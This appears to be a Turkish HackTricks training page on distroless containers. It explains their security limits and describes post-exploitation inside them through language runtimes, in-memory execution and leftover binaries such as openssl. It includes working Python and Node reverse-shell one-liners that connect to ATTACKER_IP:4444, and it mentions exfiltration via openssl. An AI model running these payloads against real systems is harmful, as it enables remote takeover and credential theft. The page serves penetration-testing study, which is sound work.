# <span class="translation-source-anchor" id="distroless-containers"></span>Distroless Container’lar

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Genel Bakış

**Distroless** bir container imajı, tek bir uygulamayı çalıştırmak için gereken **asgari çalışma zamanı bileşenlerini** içerir; paket yöneticileri, kabuklar ve geniş kapsamlı genel kullanıcı alanı araçları gibi dağıtımlarda alışılmış araçları bilerek çıkarır. Uygulamada distroless imajlar çoğunlukla yalnızca uygulama ikilisini veya çalışma zamanını, paylaşılan kitaplıklarını, sertifika paketlerini ve çok küçük bir dosya sistemi düzenini içerir. <sup>[[1]](#references)</sup>

Amaç, distroless’in yeni bir çekirdek yalıtım mekanizması olduğunu söylemek değildir. Distroless bir **imaj tasarım stratejisidir**. Container dosya sisteminin **içinde** nelerin kullanılabilir olduğunu değiştirir; çekirdeğin container’ı nasıl yalıttığını değil. Bu ayrım önemlidir; çünkü distroless, saldırganın kod çalıştırma yetkisi elde ettikten sonra kullanabileceği şeyleri azaltarak ortamı güçlendirir. Ad alanlarının, seccomp’un, yeteneklerin, AppArmor’ın, SELinux’un veya başka herhangi bir çalışma zamanı yalıtım mekanizmasının yerini almaz.

## <span class="translation-source-anchor" id="why-distroless-exists"></span>Distroless Neden Var?

Distroless imajlar öncelikle şunları azaltmak için kullanılır:

- imaj boyutunu
- imajın operasyonel karmaşıklığını
- güvenlik açıkları içerebilecek paket ve ikili dosyaların sayısını
- saldırganın varsayılan olarak kullanabileceği istismar sonrası araçların sayısını

Distroless imajların üretim ortamındaki uygulama dağıtımlarında popüler olmasının nedeni budur. Kabuk, paket yöneticisi ve neredeyse hiç genel amaçlı araç içermeyen bir container’ı operasyonel açıdan anlamak genellikle daha kolaydır; ele geçirildikten sonra etkileşimli biçimde kötüye kullanmak da daha zordur.

Bilinen distroless tarzı imaj ailelerine örnekler:

- Google’ın distroless imajları <sup>[[1]](#references)</sup>
- Chainguard’ın güçlendirilmiş/minimal imajları <sup>[[2]](#references)</sup>

Bir iş yükünün kabuk içerip içermediğini değerlendirirken imaj etiketini dikkatle kontrol edin. [Google Distroless hata ayıklama imajları](https://github.com/GoogleContainerTools/distroless#debug-images), `:debug` ve `:debug-nonroot` varyantları da dahil olmak üzere BusyBox kabuğu içerir. Bu varyantları sorun giderme için saklayın; kabuksuz çalışması amaçlanan üretim iş yükleri için karşılık gelen hata ayıklama içermeyen imajı seçin.

## <span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>Distroless Ne Anlama Gelmez?

Distroless bir container **şunlar anlamına gelmez**:

- otomatik olarak root’suz olması
- otomatik olarak ayrıcalıksız olması
- otomatik olarak salt okunur
- seccomp, AppArmor veya SELinux tarafından otomatik olarak korunan
- konteynerden kaçışa karşı otomatik olarak güvenli

Distroless bir imajı `--privileged`, ana makine ad alanlarının paylaşımı, tehlikeli bağlama bağlamaları veya bağlanmış bir çalışma zamanı soketiyle çalıştırmak hâlâ mümkündür. Bu senaryoda imaj minimal olabilir, ancak konteyner yine de son derece güvensiz olabilir. Distroless, **kullanıcı alanı saldırı yüzeyini** değiştirir; **çekirdek güven sınırını** değil.

## <span class="translation-source-anchor" id="typical-operational-characteristics"></span>Tipik İşletim Özellikleri

Bir distroless konteyneri ele geçirdiğinizde, genellikle ilk fark ettiğiniz şey, alışıldık varsayımların artık geçerli olmadığıdır. `sh`, `bash`, `ls`, `id`, `cat` bulunmayabilir; hatta bazen alışıldık yöntemlerinizin beklediği şekilde çalışan libc tabanlı bir ortam bile olmayabilir. Araç eksikliği hata ayıklama, olay müdahalesi ve istismar sonrası süreçleri farklı hâle getirdiğinden, bu durum hem saldırı hem de savunma tarafını etkiler.

En yaygın örüntüler şunlardır:

- uygulama çalışma zamanı vardır, ancak başka pek bir şey yoktur
- kabuk tabanlı yükler, kabuk bulunmadığı için başarısız olur
- yardımcı ikili dosyalar eksik olduğundan yaygın numaralandırma tek satırlık komutları başarısız olur
- salt okunur rootfs veya yazılabilir tmpfs konumlarında `noexec` gibi dosya sistemi korumaları da genellikle bulunur

İnsanların genellikle "distroless'i silahlandırmak"tan söz etmesine yol açan şey bu bileşimdir.

## <span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>Distroless ve İstismar Sonrası Süreçler

Distroless bir ortamda saldırganlar için temel zorluk her zaman ilk RCE değildir. Çoğu zaman asıl mesele sonrasında olanlardır. İstismar edilen iş yükü Python, Node.js, Java veya Go gibi bir dilin çalışma zamanında kod yürütme olanağı sağlıyorsa rastgele mantık yürütebilirsiniz; ancak bunu diğer Linux hedeflerinde yaygın olan normal, kabuk merkezli iş akışlarıyla yapamayabilirsiniz.

Bu, istismar sonrası sürecin genellikle şu üç yönden birine kaydığı anlamına gelir:

1. Ortamı numaralandırmak, soketleri açmak, dosyaları okumak veya ek yükler yerleştirmek için **mevcut dil çalışma zamanını doğrudan kullanın** .
2. Dosya sistemi salt okunursa veya yazılabilir konumlar `noexec` olarak bağlanmışsa **kendi araçlarınızı belleğe yükleyin** .
3. Uygulama veya bağımlılıkları beklenmedik ölçüde kullanışlı bir şey içeriyorsa **imajda zaten bulunan mevcut ikili dosyaları kötüye kullanın** .

## <span class="translation-source-anchor" id="abuse"></span>Kötüye Kullanım

### <span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>Mevcut Çalışma Zamanını Listeleme

Distroless container’ların çoğunda kabuk bulunmaz, ancak yine de bir uygulama çalışma zamanı vardır. Hedef bir Python hizmetiyse Python vardır. Hedef Node.js ise Node vardır. Bu, çoğu zaman `/bin/sh`’yi hiç çalıştırmadan dosyaları listelemek, ortam değişkenlerini okumak, ters kabuklar açmak ve bellekte yürütme hazırlamak için yeterli işlevsellik sağlar.

Python ile basit bir örnek:

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

Node.js ile basit bir örnek:

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- çoğu zaman kimlik bilgileri veya hizmet uç noktalarını da içeren ortam değişkenlerinin alınması
- `/bin/ls` olmadan dosya sisteminin listelenmesi
- yazılabilir yolların ve bağlanmış gizli bilgilerin belirlenmesi

### <span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>`/bin/sh` Olmadan Etkileşimli Çalışma Zamanı

İmajda `sh` veya `bash` yoksa klasik kabuk tabanlı ters kabuk başarısız olur. Bu durumda, var olmayan bir kabuk başlatmak yerine kurulu dilin çalışma zamanında etkileşimli bir oturum açın.

Örneğin, bu Python yükü bir soket üzerinden etkileşimli bir Python konsoluna yönlendirme yapar:

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

Node.js ile eşdeğer yaklaşım, bir soket üzerinden alınan JavaScript’i değerlendirebilir. Bu bir JavaScript REPL’idir, işletim sistemi kabuğu değildir; dosya sistemi, süreç ve ağ işlemleri Node’un API’leri aracılığıyla gerçekleştirilmelidir:

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

Her iki örnek de giden bağlantı ve kullanılabilir bir yorumlayıcı gerektirir; ikisi de yalnızca bu yorumlayıcının sunduğu işlevleri sağlar.

İmajda beklenmedik şekilde `/bin/sh` varsa, klasik yorumlayıcı destekli kabuk yükleri hâlâ kullanışlıdır. Bunlar, gerçekten kabuksuz olmadıkları için ayrı gösterilmiştir:

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

Eski Python komut döngüsü kalıbı, `/bin/sh` bulunduğu ancak etkileşimli bir PTY’nin kullanışsız olduğu durumlarda da işe yarar. Gerçek bağımlılığı açıkça belirtmek için burada korunmuştur: `subprocess.run(..., shell=True)`, sistem kabuğunu çağırır ve bu nedenle kabuk kullanmayan bir teknik **değildir** .

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>Tam Örnek: Kabuksuz Python Komut Döngüsü

İmajda Python varsa ancak hiçbir kabuk yoksa, yerel bir Python REPL’i dosya sistemi, ortam ve ağ incelemesini yine de destekleyebilir:

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

Bu döngü `/bin/sh`’yi çağırmaz. Python ifadelerini ve deyimlerini doğrudan değerlendirir; bu nedenle işlemlerde kabuk komutları yerine Python API’leri kullanılmalıdır. Bu sınırlamaya rağmen temel bir kabuğun sağladığı etkilerin çoğunu sunabilir: dosya sistemi ve ortamın listelenmesi, verilere erişim, ağ etkinliği ve kurulu çalışma zamanı üzerinden başka yüklerin hazırlanması.

### <span class="translation-source-anchor" id="in-memory-tool-execution"></span>Bellek İçi Araç Yürütme

Distroless imajlar çoğu zaman şunlarla birlikte kullanılır:

- `readOnlyRootFilesystem: true`
- yazılabilir ancak `noexec` olan `/dev/shm` gibi tmpfs dosya sistemleri
- paket yönetimi araçlarının bulunmaması

Bu birleşim, klasik “ikili dosyayı diske indirip çalıştırma” iş akışlarını güvenilmez hâle getirir. Bu durumlarda bellekten çalıştırma teknikleri başlıca çözüm hâline gelir.

Bunun için ayrılmış sayfa:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Buradaki en ilgili teknikler:

- `memfd_create` + betik çalışma ortamları üzerinden `execve` <sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

Python, Node.js veya PHP hizmetlerinde giriş noktası; şablon enjeksiyonu, prototip kirliliği ya da güvenli olmayan değerlendirme gibi bir uygulama hatası olabilir. İşlem içinde kod yürütülmesini sağlıyorsa, `/proc/self/mem` tekniği kabuk ya da diskte yürütülebilir bir dosya olmadan bir yükleyici çalıştırabilir. Bu, konteyner sürecinin kimliğiyle yürütme olarak kalır; konteynerden kaçış için ayrı bir çalışma zamanı veya ana makine sınırı zafiyeti gerekir. Ön koşullar için [salt okunur/noexec/distroless tekniklerine](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md) bakın.

### <span class="translation-source-anchor" id="existing-binaries-already-in-the-image"></span>İmajda Zaten Bulunan İkili Dosyalar

Bazı distroless imajlarda, güvenlik ihlalinden sonra işe yarar hâle gelen ve operasyonel açıdan gerekli ikili dosyalar hâlâ bulunur. Sıkça gözlemlenen örneklerden biri `openssl`'dir; çünkü uygulamaların kripto veya TLS ile ilgili işler için buna ihtiyacı olabilir.

Hızlı bir arama kalıbı:

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

`openssl` mevcutsa şu amaçlarla kullanılabilir:

- giden TLS bağlantıları
- izin verilen bir çıkış kanalı üzerinden veri sızdırma
- kodlanmış/şifrelenmiş blob'lar aracılığıyla yük verilerini hazırlama

Kötüye kullanımın tam biçimi gerçekte nelerin yüklü olduğuna bağlıdır; ancak genel fikir şudur: distroless, “hiçbir araç yok” anlamına gelmez; “normal bir dağıtım imajına kıyasla çok daha az araç var” anlamına gelir.

## <span class="translation-source-anchor" id="checks"></span>Kontroller

Bu kontrollerin amacı, imajın uygulamada gerçekten distroless olup olmadığını ve istismar sonrası kullanım için hangi çalışma zamanı veya yardımcı ikili dosyaların hâlâ mevcut olduğunu belirlemektir.

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

Burada dikkat edilmesi gerekenler:

- Kabuk yoksa ancak Python veya Node gibi bir çalışma zamanı mevcutsa, istismar sonrası süreç çalışma zamanı üzerinden yürütmeye yönelmelidir.
- Kök dosya sistemi salt okunursa ve `/dev/shm` yazılabilir ancak `noexec` ise bellekten çalıştırma teknikleri çok daha önemli hâle gelir.
- `openssl`, `busybox` veya `java` gibi yardımcı ikili dosyalar varsa, daha fazla erişim elde etmek için yeterli işlevsellik sunabilirler.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Çalışma Zamanı Varsayılanları

| Görüntü / platform tarzı | Varsayılan durum | Tipik davranış | Yaygın manuel zayıflatma yöntemleri |
| --- | --- | --- | --- |
| Google distroless tarzı görüntüler | Tasarım gereği asgari kullanıcı alanı | Kabuk yok, paket yöneticisi yok; yalnızca uygulama/çalışma zamanı bağımlılıkları | hata ayıklama katmanları veya yan kapsayıcı kabukları eklemek, busybox ya da araçları kopyalamak |
| Chainguard minimal görüntüleri | Tasarım gereği asgari kullanıcı alanı | Azaltılmış paket kapsamı; genellikle tek bir çalışma zamanına veya hizmete odaklanır | `:latest-dev` ya da hata ayıklama varyantlarını kullanmak, derleme sırasında araçları kopyalamak |
| Distroless görüntüler kullanan Kubernetes iş yükleri | Pod yapılandırmasına bağlıdır | Distroless yalnızca kullanıcı alanını etkiler; Pod'un güvenlik duruşu yine de Pod spesifikasyonuna ve çalışma zamanı varsayılanlarına bağlıdır | geçici hata ayıklama kapsayıcıları eklemek, ana makine bağlamaları veya ayrıcalıklı Pod ayarları kullanmak |
| Distroless görüntüler çalıştıran Docker / Podman | Çalıştırma bayraklarına bağlıdır | Asgari dosya sistemi; ancak çalışma zamanı güvenliği yine de bayraklara ve arka plan programı yapılandırmasına bağlıdır | `--privileged`, ana makine ad alanlarını paylaşma, çalışma zamanı yuvası bağlamaları, yazılabilir ana makine bağlamaları |

Önemli nokta, distroless'in bir **görüntü özelliği** olduğu, çalışma zamanı koruması olmadığıdır. Değeri, ihlal sonrasında dosya sistemi içinde kullanılabilir olanları azaltmasından gelir. Çok aşamalı derlemeler, derleme araçlarını son görüntüden uzak tutmanın yaygın bir yoludur. <sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>İlgili Sayfalar

Distroless ortamlarda sıklıkla gereken dosya sistemi ve bellek yürütme atlatmaları için:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Distroless iş yükleri için de geçerli olan kapsayıcı çalışma zamanı, soket ve bağlama kötüye kullanımları için:

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [GoogleContainerTools - Distroless kapsayıcı imajları](https://github.com/GoogleContainerTools/distroless)
- [2] [Chainguard Images belgeleri](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
